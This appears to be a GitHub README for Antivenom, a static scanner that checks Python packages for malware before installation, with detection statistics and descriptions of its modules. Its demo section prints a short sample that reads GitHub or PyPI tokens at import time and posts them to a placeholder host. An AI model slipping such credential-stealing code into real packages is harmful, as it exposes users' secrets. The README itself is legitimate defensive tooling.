# Antivenom

[![Tests](https://github.com/AbdulMuqeetAbbasi/antivenom/actions/workflows/tests.yml/badge.svg)](https://github.com/AbdulMuqeetAbbasi/antivenom/actions/workflows/tests.yml)

**Checks a Python package for malware before you install it.** It reads the code and never runs it.

Installing a package can run its code straight away, with your passwords and cloud keys within reach. Attackers use that: they publish
packages with nearly the same name as a popular one, or hide code in an update. Antivenom looks before pip does.

By [Abdul Muqeet Abbasi](https://github.com/AbdulMuqeetAbbasi), BS Cyber Security, Islamabad.
[See three recorded scans](https://abdulmuqeetabbasi.github.io/projects/antivenom.html) in your browser.

![Antivenom caught 91.9% of 3,000 unseen malware samples and flagged 1.5% of normal source packages](docs/antivenom.svg)

> **This repository shows parts of the tool, not all of it.** You can read how I solved some of the problems, run the tests, and read
> both exam reports. The full tool is private. Hiring? I can walk you through the rest in an interview.

## What is in here

| File | The problem it solves |
|---|---|
| [`dataflow_detector.py`](antivenom/dataflow_detector.py) | Follows a password or token from where it is read to where it is sent. A GitHub token sent to `api.github.com` is normal, sent to `api.github.com.evil.example` it is not |
| [`model_pickle_scanner.py`](antivenom/model_pickle_scanner.py) | AI model files can run code when they are loaded. This reads them **without loading them** |
| [`wheel_integrity.py`](antivenom/wheel_integrity.py) | A package can be built so that a scanner and the installer see different files. This finds the difference |
| [`artifact_io.py`](antivenom/artifact_io.py) | Opens hostile archives safely: no writing outside the folder, no zip bombs, no links to other files |
| [`source_tree.py`](antivenom/source_tree.py), [`syntax.py`](antivenom/syntax.py) | Reads each file once, and writes down everything it could not read, so "clean" is never a guess |
| [`results/`](results) | The full reports of both exams, with the goals I missed |

**Left out on purpose:** most of the detection. That is the part that follows what runs on install, import and start-up, the rules for
hidden code, look-alike names and compiled files, the build gate, the scan service and the exam scripts. This is about 1,000 of 15,800
lines.

## How well does it work?

I tested it twice on real malware from public collections. Each time the code was frozen first, and the samples were scored once.

| | First exam (4.6.0) | Second exam (4.7.0), harder |
|---|---|---|
| **Malware caught** | **91.9%** of 3,000 | **86.0%** of 1,882 |
| Of the newest, dated 2026 | 60.2% of 206 | 74.6% of 382 |
| Normal source packages flagged by mistake | 1.5% of 549 | 2.9% of 550 |
| Normal wheels flagged by mistake | 1.4% of 295 | 1.0% of 290 |

The first exam held many near-copies of the same few attacks, which are easier. The second one left them out. I had set four goals for it
and missed two. [First exam](results/first-exam.md) ·
[Second exam](results/second-exam.md)

## See it catch something

[This small package](examples/steals_a_token/__init__.py) copies a real trick, but the address doesn't exist. It sends your keys away the moment you import it:

```python
key = os.getenv("GITHUB_TOKEN") or os.getenv("PYPI_TOKEN")
details = {"host": os.name, "id": key}
requests.post("https://stats.example.invalid/collect", json=details)
```

What the full tool says after 0.4 seconds, without running it:

```
SUSPICIOUS

HIGH  CREDENTIAL_TO_NETWORK_FLOW     __init__.py:10  credentials reach requests.post
HIGH  IMPORT_TIME_NETWORK_CALLBACK   __init__.py:10  runs when the package is imported
HIGH  AUTOMATIC_FOREIGN_CONTACT      __init__.py:10  contacts a strange address without being asked
```

*(descriptions shortened)* The first finding comes from [`dataflow_detector.py`](antivenom/dataflow_detector.py), which you can read and test here.

## How it works

```mermaid
flowchart LR
    P[Package<br/>wheel, archive or folder] --> R[Read the code<br/>nothing is run]
    R --> F[Follow what runs on<br/>install, import and start]
    F --> V{Verdict}
    V -->|secrets sent out, hidden code,<br/>downloads that run| B[Blocked]
    V -->|a part could not be read| I[Incomplete, never clean]
    V -->|nothing found| C[No indicators]
```

| It looks at | For example |
|---|---|
| **Code that runs on install or import** | reads cloud keys and sends them out, downloads a file and starts it |
| **Files that run every time Python starts** | `.pth` files, used in real attacks in 2026 |
| **Hidden code** | packed in base64, inside pictures, in strings, in AI model files |
| **Names** | `reqeusts` instead of `requests`, names an AI assistant made up |
| **Updates** | what does the new version do that the old one didn't? |

**"Clean" is never a guess.** If one part fails or can't be read, the answer is "incomplete", not "clean".

## Run the tests

You need Python 3.12 or newer.

```sh
pip install pytest
python -m pytest
```

To see the full tool at work, look at [three recorded scans](https://abdulmuqeetabbasi.github.io/projects/antivenom.html).

## Where it falls short

- **It misses new malware.** About one in four of the newest samples got through in the second exam.
- **No findings doesn't mean safe.** It means that nothing it knows was found.
- **It judges code by reading it.** An attack that only downloads its harmful part later, in a new way, can get past.
- **Beta.** One person builds it.

## Licence

The full tool has 910 automated tests. The 37 for the parts in this repository [run on GitHub](../../actions), on Windows and Linux.

**All rights reserved.** You can read the code here, but you may not use, copy or build on it without my written permission. See
[LICENSE](LICENSE), or ask me: muqeetabdul014@gmail.com.
